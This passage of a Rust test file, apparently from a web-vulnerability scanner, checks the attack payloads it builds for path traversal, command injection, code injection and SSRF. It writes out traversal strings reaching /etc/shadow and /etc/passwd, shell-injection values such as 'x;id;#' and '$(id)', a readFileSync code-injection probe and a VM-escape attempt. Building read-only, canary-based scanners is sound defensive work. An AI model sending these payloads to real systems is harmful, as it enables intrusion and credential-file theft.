    fn a_form_data_traversal_sends_text_and_real_file_parts() {
        let canary = Canary::new("multipart".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/upload",
            Entry::Body(Some("destination".to_owned())),
        );
        p.method = Method::Post;
        p.creates = true;
        p.multipart = Some(MultipartForm {
            fields: vec!["document".to_owned(), "note".to_owned()],
            file_fields: vec!["document".to_owned()],
            document: None,
        });
        p.siblings = vec![("note".to_owned(), "required-note".to_owned())];

        let oracle = create_oracle(&p, &canary, 7).unwrap();
        let attempt = oracle.present.first().unwrap();
        let body = attempt.body.as_deref().unwrap();
        assert_eq!(attempt.verb, "POST");
        assert!(attempt.headers.contains(&(
            "Content-Type".to_owned(),
            "multipart/form-data; boundary=jsspector-form-boundary".to_owned(),
        )));
        assert!(body.contains("name=\"destination\"\r\n\r\n"));
        assert!(body.contains("../../"), "traversal missing from {body:?}");
        assert!(body.contains(
            "name=\"document\"; filename=\"jsspector-upload.bin\"\r\nContent-Type: application/octet-stream\r\n\r\njsspector-upload"
        ));
        assert!(body.contains("name=\"note\"\r\n\r\nrequired-note"));
        assert!(body.ends_with("--jsspector-form-boundary--\r\n"));
    }

    #[test]
    fn command_injection_uses_computed_read_only_and_out_of_band_proofs() {
        let canary = Canary::new("t".to_owned());
        let a = attempts(
            &probe(
                VulnClass::CommandInjection,
                "/run",
                Entry::Query("host".to_owned()),
            ),
            &canary,
            0,
        );
        // Direct-executable `id`/`/usr/bin/id` attempts cover `spawn(userInput)`/`execFile(userInput)`.
        // Three separators (`;`, `|`, newline) each carry `id` on stdout and stderr, a blind `id`
        // output capture, and shell arithmetic only as the final fallback. Nothing destructive is
        // ever sent.
        assert_eq!(a.len(), 17);
        assert!(a.iter().all(|attempt| {
            !attempt.target.contains("touch")
                && !attempt.target.contains("rm%20")
                && !attempt.target.to_lowercase().contains("writefile")
        }));
        // The reflected proofs run `id` and look for `uid=` in the response.
        let reflected: Vec<_> = a
            .iter()
            .filter(|attempt| {
                matches!(&attempt.signal, Signal::ResponseContains(expected) if expected == "uid=")
            })
            .collect();
        assert_eq!(reflected.len(), 8);
        assert!(
            reflected
                .iter()
                .all(|attempt| attempt.target.contains("id"))
        );
        let computed: Vec<_> = a
            .iter()
            .filter_map(|attempt| match &attempt.signal {
                Signal::ComputedResponse {
                    expected,
                    kind: ComputedResponseKind::ShellArithmetic,
                } => Some((attempt, expected)),
                _ => None,
            })
            .collect();
        assert_eq!(computed.len(), 6);
        assert!(computed.iter().all(|(attempt, expected)| {
            attempt.target.contains("%2A") && !attempt.target.contains(expected.as_str())
        }));
        // The blind proofs pipe the real stdout of `id` to the marker under this probe's token.
        let blind: Vec<_> = a
            .iter()
            .filter(|attempt| {
                attempt.signal == Signal::CommandOutputReached(canary.service_token(0))
            })
            .collect();
        assert_eq!(blind.len(), 3);
        assert!(blind.iter().all(|attempt| {
            attempt.target.contains("jss-marker")
                && attempt.target.contains("id%7Cnode")
                && attempt.target.contains("%2Fid%2F")
        }));

        let local =
            Canary::new("t".to_owned()).with_marker_host(Some("0x7f000001:4321".to_owned()));
        let raw = command_injection_payloads(
            &probe(
                VulnClass::CommandInjection,
                "/run",
                Entry::Query("host".to_owned()),
            ),
            &local,
            0,
        );
        assert!(
            raw.iter()
                .any(|(payload, _)| { payload.contains("hostname:\"0x7f000001\",port:4321") })
        );
    }

    #[test]
    fn double_quoted_command_injection_uses_command_substitution() {
        let canary = Canary::new("quoted".to_owned());
        let mut p = probe(
            VulnClass::CommandInjection,
            "/run",
            Entry::Query("name".to_owned()),
        );
        p.cmd_quote = Some('"');
        let raw = command_injection_payloads(&p, &canary, 3);
        assert!(
            raw.first()
                .is_some_and(|(payload, _)| payload.starts_with("$("))
        );
        assert!(raw.iter().any(|(payload, signal)| {
            payload.starts_with("$(")
                && *signal == Signal::CommandOutputReached(canary.service_token(3))
        }));
    }

    #[test]
    fn the_list_for_a_path_begins_with_every_ending() {
        let canary = Canary::new("ending".to_owned());
        let endings = PLANTED_SUFFIXES.iter().chain(PLANTED_MEDIA_SUFFIXES);
        for entry in [
            Entry::Query("name".to_owned()),
            Entry::PathParam("name".to_owned()),
            Entry::Body(Some("name".to_owned())),
        ] {
            let p = probe(VulnClass::PathTraversal, "/file/{name}", entry.clone());
            let all = attempts(&p, &canary, 1);
            let sorted = each_ending_first(all.clone());
            assert_eq!(sorted.len(), all.len());
            assert!(all.iter().all(|attempt| sorted.contains(attempt)));
            for ending in endings.clone().filter(|ending| !ending.is_empty()) {
                let at = sorted.iter().position(|attempt| {
                    let text = format!("{}{:?}", attempt.target, attempt.body);
                    text.contains(&format!("jss-canary-read{ending}"))
                });
                assert!(at.is_some_and(|at| at < 25), "{entry:?} {ending} {at:?}");
            }
        }
    }

    #[test]
    fn the_attacks_for_a_place_in_a_path_climb_a_little_more_than_the_way_up() {
        let canary = Canary::new("placed".to_owned());
        let targets = |entry: Entry, path: &str, folders: usize| -> Vec<String> {
            let p = probe(VulnClass::PathTraversal, path, entry);
            paths_in_place(&p, folders, &canary)
                .into_iter()
                .map(|attempt| attempt.target)
                .collect()
        };
        let query = targets(Entry::Query("name".to_owned()), "/file", 2);
        assert_eq!(query.len(), 6);
        assert_eq!(
            query[..2],
            [
                format!("/file?name={}", encode("../../../../../etc/shadow")),
                format!("/file?name={}", encode("/etc/shadow")),
            ]
        );
        // One segment of the route, so its slashes are encoded.
        let segment = targets(Entry::PathParam("name".to_owned()), "/file/{name}", 1);
        assert_eq!(segment.len(), 6);
        assert!(
            segment
                .iter()
                .all(|target| target.matches('/').count() == 2)
        );
    }

    #[test]
    fn the_attacks_for_a_place_in_a_command_hold_no_sign_that_is_lost() {
        let canary = Canary::new("placed".to_owned());
        let values = |quote: Option<char>, lost: &str| -> Vec<String> {
            let mut p = probe(
                VulnClass::CommandInjection,
                "/run",
                Entry::Body(Some("name".to_owned())),
            );
            p.method = Method::Post;
            p.cmd_quote = quote;
            commands_in_place(&p, lost, &canary, 3)
                .into_iter()
                .map(|attempt| {
                    let body: serde_json::Value =
                        serde_json::from_str(&attempt.body.unwrap()).unwrap();
                    body["name"].as_str().unwrap().to_owned()
                })
                .collect()
        };
        let bare = values(None, "");
        assert_eq!(bare.len(), 3);
        assert_eq!(bare[..2], ["x;id>&2;false;#", "x;id;#"]);
        assert!(bare[2].contains("process.stdin"));
        assert_eq!(values(Some('\''), "")[1], "'x;id;#");
        // The start that is left, and only commands without the lost sign.
        assert_eq!(values(None, ";")[0], "x&id #");
        assert_eq!(values(None, ";&")[0], "x|id #");
        assert_eq!(values(None, ";&|")[0], "x\nid\n#");
        // The quote itself does not arrive, but a command inside of it is run too.
        assert_eq!(values(Some('"'), "\"'")[1], "$(id)");
        assert_eq!(values(Some('"'), "\"'$")[1], "`id`");
        assert!(values(Some('"'), "\"$`").is_empty());
    }

    #[test]
    fn a_fix_is_held_to_a_command_behind_every_separator() {
        let canary = Canary::new("t".to_owned());
        let p = probe(
            VulnClass::CommandInjection,
            "/run",
            Entry::Query("host".to_owned()),
        );
        let all = attempts(&p, &canary, 0);
        for proof in ["uid=", "id%7Cnode"] {
            let shows = |attempt: &&Attempt| match &attempt.signal {
                Signal::ResponseContains(expected) => expected == proof,
                Signal::CommandOutputReached(_) => attempt.target.contains(proof),
                _ => false,
            };
            let verified = all.iter().find(shows).unwrap();
            let siblings = sibling_attempts(&p, verified, &canary);
            for start in ["x%3B", "x%7C", "x%0A", "%24%28"] {
                let start = format!("host={start}");
                let found = siblings
                    .iter()
                    .any(|sibling| sibling.target.contains(&start));
                let own = verified.target.contains(&start);
                assert!(found || own, "{start} {siblings:#?}");
            }
            assert!(!siblings.contains(verified));
            // A route that shows no output shows it for none of them.
            let kind = std::mem::discriminant(&verified.signal);
            let same = |other: &Attempt| std::mem::discriminant(&other.signal) == kind;
            assert!(siblings.iter().all(same));
        }
    }

    #[test]
    fn code_injection_first_asks_javascript_to_derive_an_unreflected_value() {
        let canary = Canary::new("tok-unique".to_owned());
        let attempts = attempts(
            &probe(
                VulnClass::CodeInjection,
                "/eval",
                Entry::Query("expr".to_owned()),
            ),
            &canary,
            4,
        );
        assert!(matches!(
            &attempts[0].signal,
            Signal::Base64FileRead { path, .. } if path == "/etc/shadow"
        ));
        assert!(attempts[0].target.contains("readFileSync"));
        assert!(matches!(
            &attempts[1].signal,
            Signal::Base64FileRead { path, .. } if path == "/etc/passwd"
        ));
        let computed: Vec<_> = attempts
            .iter()
            .filter_map(|attempt| match &attempt.signal {
                Signal::ComputedResponse {
                    expected,
                    kind: ComputedResponseKind::JavaScriptArithmetic,
                } => Some((attempt, expected)),
                _ => None,
            })
            .collect();
        assert_eq!(computed.len(), 4);
        assert!(computed.iter().all(|(attempt, expected)| {
            attempt.target.contains("%2A") && !attempt.target.contains(expected.as_str())
        }));
        let host_escape = attempts
            .iter()
            .find(|attempt| attempt.target.contains("brep.box"))
            .expect("a host-function VM escape should be attempted");
        assert!(
            host_escape.target.contains("catch"),
            "an unavailable optional host API must not crash a direct eval sink"
        );
    }

    #[test]
    fn fixed_response_controls_are_valid_for_the_interpreter_they_reach() {
        let code = response_control(&probe(
            VulnClass::CodeInjection,
            "/eval",
            Entry::Query("expr".to_owned()),
        ));
        assert_eq!(code.target, "/eval?expr=0");

        let shell = response_control(&probe(
            VulnClass::CommandInjection,
            "/run",
            Entry::Query("cmd".to_owned()),
        ));
        assert_eq!(shell.target, "/run?cmd=true");

        let read = response_control(&probe(
            VulnClass::PathTraversal,
            "/read",
            Entry::Query("name".to_owned()),
        ));
        assert_eq!(read.target, "/read?name=jsspector");
    }

    #[test]
    fn a_path_param_fills_its_slot() {
        let canary = Canary::new("z".to_owned());
        let a = attempts(
            &probe(
                VulnClass::PathTraversal,
                "/barcode/{key}",
                Entry::PathParam("key".to_owned()),
            ),
            &canary,
            0,
        );
        assert!(a.iter().all(|x| x.target.starts_with("/barcode/")));
        assert!(a.iter().all(|x| !x.target.contains("{key}")));
    }

    #[test]
    fn a_directory_listing_accepts_only_its_probe_specific_filename() {
        let canary = Canary::new("shared".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/resources/{module}/{kind}",
            Entry::PathParam("module".to_owned()),
        );
        p.lists_dir = true;
        p.appended_param = Some(AppendedParam {
            name: "kind".to_owned(),
            values: vec!["info".to_owned(), "docs".to_owned()],
        });

        let a = attempts(&p, &canary, 4);
        assert_eq!(a.len(), 16);
        assert!(a.iter().all(|attempt| {
            matches!(&attempt.signal, Signal::ResponseContains(expected)
                if expected == &canary.listing_token(4))
        }));
        assert!(a.iter().all(|attempt| {
            attempt.target.contains("/info") || attempt.target.contains("/docs")
        }));
        // A different read sink in the same app session can return the generic canary document.
        // That proves neither that this directory was enumerated nor that its sink was reached.
        assert!(!reproduced(
            &a[0],
            &canary,
            &canary.planted_dir_document(),
            false,
            false,
        ));
        assert!(reproduced(
            &a[0],
            &canary,
            &format!("files: [{}]", canary.listing_token(4)),
            false,
            false,
        ));
    }

    #[test]
    fn a_path_param_ssrf_url_is_also_sent_as_one_encoded_segment() {
        let canary = Canary::new("s".to_owned());
        let a = attempts(
            &probe(
                VulnClass::Ssrf,
                "/media/{url}",
                Entry::PathParam("url".to_owned()),
            ),
            &canary,
            3,
        );
        let url = canary.service_url(3);
        assert_eq!(a.len(), 2);
        assert_eq!(a[0].target, format!("/media/{url}"));
        assert_eq!(
            a[1].target,
            format!("/media/{}", url.replace(':', "%3A").replace('/', "%2F"))
        );
        assert!(
            a.iter()
                .all(|x| x.signal == Signal::ServiceReached(canary.service_token(3)))
        );
    }

    #[test]
    fn a_catch_all_url_becomes_the_path() {
        let canary = Canary::new("w".to_owned());
        let a = attempts(
            &probe(VulnClass::PathTraversal, "/{wildcard}", Entry::Url),
            &canary,
            0,
        );
        assert!(a.iter().all(|x| x.target.starts_with('/')));
        assert!(a.iter().all(|x| !x.target.contains("{wildcard}")));
    }

    #[test]
    fn a_mounted_catch_all_url_traversal_rides_beneath_the_mount_prefix() {
        // A sub-router mounted under a prefix (`app.use('/css', router)` with `router.get('/*')`)
        // reads the request path and interpolates it into a file path. The router runs only for
        // requests whose path begins with `/css`, so every climbing payload must ride beneath that
        // prefix, not at the root, or the request never reaches the handler.
        let canary = Canary::new("tok".to_owned());
        let a = attempts(
            &probe(VulnClass::PathTraversal, "/css/{wildcard}", Entry::Url),
            &canary,
            0,
        );
        assert!(
            a.iter().all(|x| x.target.starts_with("/css/")),
            "every payload rides under the mount: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
        assert!(a.iter().all(|x| !x.target.contains("{wildcard}")));
        // The `/etc/passwd` OS-file read climbs out of the mount: `/css/<../ ...>etc/passwd`.
        assert!(
            a.iter()
                .any(|x| x.target.starts_with("/css/") && x.target.ends_with("/etc/passwd")),
            "a climbing read reaches an absolute OS path: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
    }

    #[test]
    fn route_literal_prefix_is_the_slot_free_lead() {
        assert_eq!(route_literal_prefix("/css/{wildcard}"), "/css");
        assert_eq!(route_literal_prefix("/{wildcard}"), "");
        assert_eq!(route_literal_prefix("/clients"), "/clients");
        assert_eq!(route_literal_prefix("/a/b/{id}/c"), "/a/b");
    }

    /// An SSRF through the request target itself (`new URL(req.url, base)`): the marker URL as a
    /// path, then as an absolute-form request target, then the marker host as a protocol-relative
    /// path (`//host/..`) for a handler that resolves only the path against a fixed base — all tied to
    /// the probe's own token.
    #[test]
    fn a_url_ssrf_is_also_sent_as_an_absolute_form_target() {
        let canary = Canary::new("u".to_owned());
        let a = attempts(
            &probe(VulnClass::Ssrf, "/{wildcard}", Entry::Url),
            &canary,
            4,
        );
        let url = canary.service_url(4);
        let token = canary.service_token(4);
        let targets: Vec<&str> = a.iter().map(|x| x.target.as_str()).collect();
        assert_eq!(
            targets,
            [
                url.clone(),
                format!("/{url}"),
                format!("//{MARKER_HOST}/{token}")
            ]
        );
        // The protocol-relative payload overrides the host of a path-only proxy (`new URL(url.pathname,
        // base)`) while still carrying the probe token, and it never degrades to an ordinary path.
        assert!(
            a.iter()
                .any(|x| x.target == format!("//{MARKER_HOST}/{token}")),
            "{targets:?}"
        );
        assert!(a.iter().all(|x| x.verb == "GET" && x.body.is_none()));
        assert!(
            a.iter()
                .all(|x| x.signal == Signal::ServiceReached(canary.service_token(4)))
        );
        // Other classes through the URL keep the path form only.
        let traversal = attempts(
            &probe(VulnClass::PathTraversal, "/{wildcard}", Entry::Url),
            &canary,
            4,
        );
        assert!(traversal.iter().all(|x| x.target.starts_with('/')));
    }

    #[test]
    fn a_use_mount_traversal_places_the_payload_under_the_mount_path() {
        // A middleware mounted at `/clients` only runs for requests under that prefix and reads the
        // full original URL, so the climbing payload must ride beneath the mount, not at the root.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::PathTraversal, "/clients", Entry::Url);
        p.method = Method::Use;
        let a = attempts(&p, &canary, 1);
        assert!(a.iter().all(|x| x.verb == "GET"));
        assert!(
            a.iter().all(|x| x.target.starts_with("/clients/")),
            "every payload rides under the mount: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
        assert!(
            a.iter().any(|x| x.target == "/clients/../../../etc/passwd"),
            "a climbing payload reaches outside the mount: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_use_mount_url_ssrf_overrides_the_host_under_the_mount_prefix() {
        // A proxy middleware mounted at `/mcp` resolves the full original URL against a base
        // (`new URL(req.originalUrl, base)`). The router dispatches on the request-target's path,
        // so a host-override request reaches the handler only while its path keeps the `/mcp`
        // prefix. The absolute-form and protocol-relative marker targets must carry the prefix
        // ahead of the probe token, while a plain path payload still rides under the mount.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::Ssrf, "/mcp", Entry::Url);
        p.method = Method::Use;
        let a = attempts(&p, &canary, 1);
        let token = canary.service_token(1);
        let targets: Vec<&str> = a.iter().map(|x| x.target.as_str()).collect();
        // Absolute-form host override, routed under the mount: `http://jss-marker/mcp/<token>`.
        let absolute = format!("http://{MARKER_HOST}/mcp/{token}");
        assert!(
            a.iter()
                .any(|x| x.target == absolute && x.signal == Signal::ServiceReached(token.clone())),
            "no mounted absolute-form host override in {targets:?}"
        );
        // Protocol-relative host override, also under the mount: `//jss-marker/mcp/<token>`.
        let protocol_relative = format!("//{MARKER_HOST}/mcp/{token}");
        assert!(
            a.iter().any(|x| x.target == protocol_relative
                && x.signal == Signal::ServiceReached(token.clone())),
            "no mounted protocol-relative host override in {targets:?}"
        );
        // A host-override target whose path dropped the mount prefix would never route to the
        // handler, so none is emitted bare.
        assert!(
            !a.iter()
                .any(|x| x.target == format!("http://{MARKER_HOST}/{token}")
                    || x.target == format!("//{MARKER_HOST}/{token}")),
            "a host override lost the mount prefix: {targets:?}"
        );
        assert!(a.iter().all(|x| x.verb == "GET" && x.body.is_none()));
    }

    #[test]
    fn a_url_ssrf_tries_the_marker_in_each_mined_query_param_under_each_gate() {
        // The request URL feeds a query parameter that chooses the outbound host; the marker URL is
        // sent in each mined parameter, under each path the handler dispatches on.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::Ssrf, "/wallpaper-proxy", Entry::Url);
        p.gate_paths = vec![
            "/wallpaper-proxy/we".to_owned(),
            "/wallpaper-proxy/second".to_owned(),
        ];
        p.url_query_params = vec!["base".to_owned(), "unrelated".to_owned()];
        p.siblings = vec![("type".to_owned(), "image".to_owned())];
        let a = attempts(&p, &canary, 1);
        let want = format!(
            "/wallpaper-proxy/we?base={}",
            encode(&canary.service_url(1))
        );
        assert_eq!(
            a.first().map(|attempt| attempt.target.as_str()),
            Some(want.as_str()),
            "the source-derived query placement must lead the wildcard fallbacks"
        );
        assert!(
            a.get(1)
                .is_some_and(|attempt| attempt.target.starts_with("/wallpaper-proxy/second?base=")),
            "the likely parameter must cross every route before unrelated parameters: {:?}",
            a.iter().take(4).map(|x| &x.target).collect::<Vec<_>>()
        );
        assert!(
            a.first()
                .is_some_and(|attempt| !attempt.target.contains("type="))
                && a.iter().any(|attempt| attempt.target.starts_with(&want)
                    && attempt.target.contains("&type=image")),
            "minimal attempts lead, with required-sibling variants retained as fallbacks"
        );
        assert!(
            a.iter()
                .any(|x| x.target == want
                    && x.signal == Signal::ServiceReached(canary.service_token(1))),
            "no query-param marker attempt in {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
        // The payload value is the marker URL, never a target-specific host.
        assert!(a.iter().all(|x| !x.target.contains("127.0.0.1")));
    }

    #[test]
    fn a_url_sourced_command_injection_rides_each_query_param_under_the_gate() {
        // The request URL is parsed and the tainted value is read from a query parameter the handler
        // dispatches to, so the shell payload must ride that parameter under the gate path rather
        // than the raw request path.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::CommandInjection, "/{wildcard}", Entry::Url);
        p.gate_paths = vec!["/api/github/repos".to_owned()];
        p.url_query_params = vec!["owner".to_owned()];

        let a = attempts(&p, &canary, 1);
        assert!(
            a.iter()
                .any(|x| x.target.starts_with("/api/github/repos?owner=")),
            "no query-param command-injection attempt: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
        // A separator-bearing, read-only `id` payload rides that parameter, percent-encoded so the
        // query survives. Command verification must never write a marker file.
        assert!(
            a.iter()
                .any(|x| x.target.starts_with("/api/github/repos?owner=")
                    && x.target.contains("id")
                    && !x.target.contains("touch")),
            "the injected command never reaches the mined query parameter: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
    }

    #[test]
    fn url_query_targets_prioritize_each_parameter_across_dispatch_paths() {
        let mut p = probe(VulnClass::PathTraversal, "/{wildcard}", Entry::Url);
        p.gate_paths = vec!["/status".to_owned(), "/folders".to_owned()];
        p.url_query_params = vec!["q".to_owned(), "unrelated".to_owned()];
        assert_eq!(
            url_query_targets(&p),
            vec![
                ("/status".to_owned(), "q".to_owned()),
                ("/folders".to_owned(), "q".to_owned()),
                ("/status".to_owned(), "unrelated".to_owned()),
                ("/folders".to_owned(), "unrelated".to_owned()),
            ]
        );
        assert!(matches!(
            oracle_placements(&p).first(),
            Some(OraclePlacement::Query { gate, param }) if gate == "/status" && param == "q"
        ));
        p.lists_dir = true;
        let listing = attempts(&p, &Canary::new("tok".to_owned()), 1);
        assert!(
            listing
                .first()
                .is_some_and(|attempt| attempt.target.starts_with("/status?q=%2Ftmp%2F")),
            "directory listing did not prioritize the parsed query: {listing:?}"
        );
    }

    #[test]
    fn a_url_sourced_command_injection_rides_the_raw_query_string_under_the_gate() {
        // A handler that reads the whole query string off the raw request URL
        // (`req.url.split('?')[1]`) parses no named parameter, so the shell payload is the raw query
        // string, under each gate path the handler dispatches on.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::CommandInjection, "/{wildcard}", Entry::Url);
        p.gate_paths = vec!["/api/ids".to_owned()];
        p.cmd_quote = Some('\'');

        let a = attempts(&p, &canary, 1);
        // A reflected `id` oracle rides the raw query under the gate, breaking out of the single quote.
        assert!(
            a.iter().any(|x| x.target == "/api/ids?'x;id;#"
                && matches!(&x.signal, Signal::ResponseContains(e) if e == "uid=")),
            "no raw-query command-injection attempt: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
        // Every raw-query attempt under the gate is free of spaces and control characters, so an HTTP
        // client sends it verbatim and the non-decoding handler sees the metacharacters intact.
        let raw: Vec<&Attempt> = a
            .iter()
            .filter(|x| x.target.starts_with("/api/ids?"))
            .collect();
        assert!(!raw.is_empty());
        assert!(
            raw.iter()
                .all(|x| x.target.bytes().all(|b| (0x21..=0x7e).contains(&b))),
            "a raw-query attempt carried a space/control character: {:?}",
            raw.iter().map(|x| &x.target).collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_url_sourced_traversal_probes_each_query_param_under_the_gate_with_an_image_canary() {
        // The request URL is parsed and the file path is read from a query parameter of it, so the
        // climbing payload must ride that parameter under the gate path, not the request path.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::PathTraversal, "/{wildcard}", Entry::Url);
        p.gate_paths = vec!["/story.png".to_owned()];
        p.url_query_params = vec!["coinIcon".to_owned()];

        let a = attempts(&p, &canary, 1);
        assert!(
            a.iter()
                .any(|x| x.target.starts_with("/story.png?coinIcon=")),
            "no query-param traversal attempt: {:?}",
            a.iter().map(|x| &x.target).collect::<Vec<_>>()
        );

        // The read oracle offers a candidate climbing to the valid-image canary via the query
        // parameter, so a sink that re-encodes the file (never echoing it) still shows a
        // found/not-found differential; present and absent differ only in the climbed name.
        let img_name = canary
            .planted_image_file()
            .trim_start_matches('/')
            .to_owned();
        let oracles = read_oracle(&p, &canary, 1);
        assert!(
            oracles.first().is_some_and(|oracle| {
                oracle.present_value.ends_with("etc/shadow")
                    && matches!(
                        &oracle.proof,
                        ReadOracleProof::SensitiveFile { path } if path == "/etc/shadow"
                    )
            }),
            "a real /etc/shadow read should be the first blind-read proof"
        );
        let media = oracles
            .iter()
            .find(|oracle| oracle.present_value == "/tmp/jss-canary-read.wav")
            .expect("an absolute extension-gated media oracle should remain available");
        assert!(
            media.deferred,
            "generic extension guessing must wait until focused and ordinary traversal probes fail"
        );
        assert!(
            media.present.target.starts_with("/story.png?coinIcon=")
                && media.absent_value.ends_with(".wav")
                && media.absent_sub_value.ends_with(".wav"),
            "absolute media oracle did not preserve the extension across controls"
        );
        assert!(
            oracles.iter().any(|o| {
                o.present.target.starts_with("/story.png?coinIcon=")
                    && o.present_value.ends_with(&img_name)
                    && o.absent.target.starts_with("/story.png?coinIcon=")
                    && o.present.target != o.absent.target
            }),
            "no image-canary query oracle: {:?}",
            oracles
                .iter()
                .map(|o| &o.present.target)
                .collect::<Vec<_>>()
        );
        assert!(
            oracles.iter().any(|oracle| !oracle.deferred),
            "focused read oracles must remain in the early phase"
        );
        // The found canary's path never carries the token: the differential, not reflected content,
        // is the proof, so a handler that merely echoes the request cannot satisfy it.
        assert!(
            oracles
                .iter()
                .all(|o| !o.present_value.contains(&canary.token))
        );
    }

    #[test]
    fn a_directory_listing_read_oracle_climbs_to_the_planted_canary_directory() {
        // A `fs.readdirSync` sink lists a directory and never echoes the listing. Its only planted
        // fixture is the canary *directory*; the bare file/image canaries are not planted for it and
        // would make the sink error like a miss. The fallback read oracle must therefore climb to the
        // planted directory so the handler's found branch (a real directory to enumerate) differs
        // from a not-found path.
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/latest",
            Entry::Query("id".to_owned()),
        );
        p.lists_dir = true;

        let oracles = read_oracle(&p, &canary, 1);
        assert!(!oracles.is_empty());
        assert!(
            oracles
                .iter()
                .all(|oracle| oracle.present_value.ends_with("tmp/jss-canary-read.d")),
            "listing oracle did not target the planted /tmp directory: {:?}",
            oracles
                .iter()
                .map(|oracle| &oracle.present_value)
                .collect::<Vec<_>>()
        );
        // The found directory's path never carries the token: the differential, not reflected
        // content, is the proof.
        assert!(
            oracles
                .iter()
                .all(|o| !o.present_value.contains(&canary.token))
        );
    }

    #[test]
    fn a_fixed_suffix_read_oracle_climbs_to_the_tmp_canary_directory() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/debug/{sessionId}",
            Entry::PathParam("sessionId".to_owned()),
        );
        p.read_suffix = Some("session.json".to_owned());

        let oracles = read_oracle(&p, &canary, 1);
        assert!(!oracles.is_empty());
        assert!(
            oracles
                .iter()
                .all(|oracle| oracle.present_value.ends_with("tmp/jss-canary-read.d")),
            "fixed-suffix oracle did not target the planted /tmp directory: {:?}",
            oracles
                .iter()
                .map(|oracle| &oracle.present_value)
                .collect::<Vec<_>>()
        );
        assert!(oracles.iter().all(|oracle| matches!(
            &oracle.proof,
            ReadOracleProof::CraftedFixture {
                effective_path,
                constraint: Some(constraint),
            } if effective_path == "/tmp/jss-canary-read.d/session.json"
                && constraint.contains("session.json")
        )));
    }

    #[test]
    fn an_appended_filename_extension_uses_an_exact_crafted_file() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::PathTraversal,
            "/users/{userId}",
            Entry::PathParam("userId".to_owned()),
        );
        p.read_filename_suffix = Some(".json".to_owned());

        let oracles = read_oracle(&p, &canary, 1);
        assert!(!oracles.is_empty());
        assert!(
            oracles.iter().any(|oracle| matches!(
                &oracle.proof,
                ReadOracleProof::SensitiveFile { path } if path == "/etc/shadow"
            )),
            "an inferred filename suffix may be a conditional fallback, so sensitive files must still be tried"
        );
        assert!(
            oracles.iter().any(|oracle| matches!(
                &oracle.proof,
                ReadOracleProof::CraftedFixture {
                    effective_path,
                    constraint: Some(constraint),
                } if effective_path.ends_with(".json") && constraint.contains(".json")
            )),
            "the exact suffixed fixture must remain the fallback"
        );
    }

    #[test]
    fn the_marker_file_is_planted_with_whatever_ending_the_handler_appends() {
        let canary = Canary::new("tok".to_owned());
        // `.log` and `.min.map` are not in the list that is planted ahead of time. The oracle names
        // them, so the replay before and after a fix has to be able to plant them.
        for ending in [".json", ".log", ".min.map", "_v2.html", "-draft"] {
            let mut p = probe(
                VulnClass::PathTraversal,
                "/files/{name}",
                Entry::PathParam("name".to_owned()),
            );
            p.read_filename_suffix = Some(ending.to_owned());
            let named: Vec<String> = read_oracle(&p, &canary, 1)
                .into_iter()
                .filter_map(|oracle| match oracle.proof {
                    ReadOracleProof::CraftedFixture { effective_path, .. } => Some(effective_path),
                    ReadOracleProof::SensitiveFile { .. } => None,
                })
                .collect();
            assert!(!named.is_empty(), "{ending}");
            for path in named {
                let contents = canary.fixture_contents(&path);
                let contents = contents.unwrap_or_else(|| panic!("`{path}` was refused"));
                let image = path.starts_with(&canary.planted_image_file());
                assert_eq!(image, contents == PLANTED_IMAGE_PNG, "{path}");
                assert_eq!(
                    !image,
                    String::from_utf8_lossy(&contents).contains("CANARY tok"),
                    "{path}"
                );
            }
        }
        assert!(canary.is_planted_at_start("/tmp/jss-canary-read.json"));
        assert!(!canary.is_planted_at_start("/tmp/jss-canary-read.log"));
    }

    #[test]
    fn no_other_file_is_planted_for_a_read() {
        let canary = Canary::new("tok".to_owned());
        for path in [
            "/etc/passwd",
            "/tmp/other.log",
            "/tmp/jss-canary-read/../../etc/cron.d/x",
            "/tmp/jss-canary-read.log/../x",
            "/tmp/jss-canary-read'; id; '",
            "/tmp/jss-canary-read $(id)",
            // The canary directory is a folder, not a file.
            "/tmp/jss-canary-read.d",
            "/tmp/jss-canary-read.d/",
            "/tmp/jss-canary-read.d/../x",
        ] {
            assert_eq!(canary.fixture_contents(path), None, "{path}");
        }
        assert!(
            canary
                .fixture_contents("/tmp/jss-canary-read.d/session.json")
                .is_some()
        );
    }

    #[test]
    fn canary_is_planted_under_the_gz_precompressed_suffix() {
        // A precompressed-asset handler serves `<name>.gz` when the client asks for the bare
        // `<name>` (`express-static-gzip`, webpack `.gz` emits). The read oracles request the bare
        // canary name and rely on the handler appending the suffix, so the canary must exist under
        // `.gz` for the found branch to be observable.
        let canary = Canary::new("abc123".to_owned());
        let planted = canary.planted_files();
        assert!(
            planted.iter().any(|p| p == "/tmp/jss-canary-read.gz"),
            "{planted:?}"
        );
        // The bare-name read is still planted, so a handler that does not append a suffix is covered.
        assert!(
            planted.iter().any(|p| p == "/tmp/jss-canary-read"),
            "{planted:?}"
        );
    }

    #[test]
    fn a_condition_in_the_code_of_a_filter_holds_or_does_not() {
        let probe = probe(
            VulnClass::CodeInjection,
            "/orders",
            Entry::Query("id".to_owned()),
        );
        let ask = |quote, holds| filter_code_attempt(&probe, quote, 21, holds).1;
        assert_eq!(ask(None, true), "0||[21]==21");
        assert_eq!(ask(None, false), "0||[21]==22");
